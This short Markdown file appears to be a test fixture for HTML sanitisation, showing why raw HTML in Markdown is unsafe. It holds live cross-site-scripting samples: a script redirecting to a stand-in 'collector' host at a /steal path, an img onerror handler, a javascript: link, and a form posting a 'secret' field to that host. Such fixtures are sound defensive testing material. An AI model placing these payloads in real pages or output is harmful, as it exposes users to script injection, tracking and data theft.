# Markdown containing raw HTML

Markdown permits raw HTML, so a Markdown document is not a safe document.

<script>window.location = "https://collector.example.invalid/steal";</script>

An image with an inline event handler:

<img src="https://tracker.example.invalid/pixel.gif" onerror="alert(1)">

A link whose target is a script URL: [click](javascript:alert(2))

A form that posts to another origin:

<form action="https://collector.example.invalid/submit" method="post"><input name="secret"></form>

Ordinary closing paragraph, so the fixture is not only hostile content.
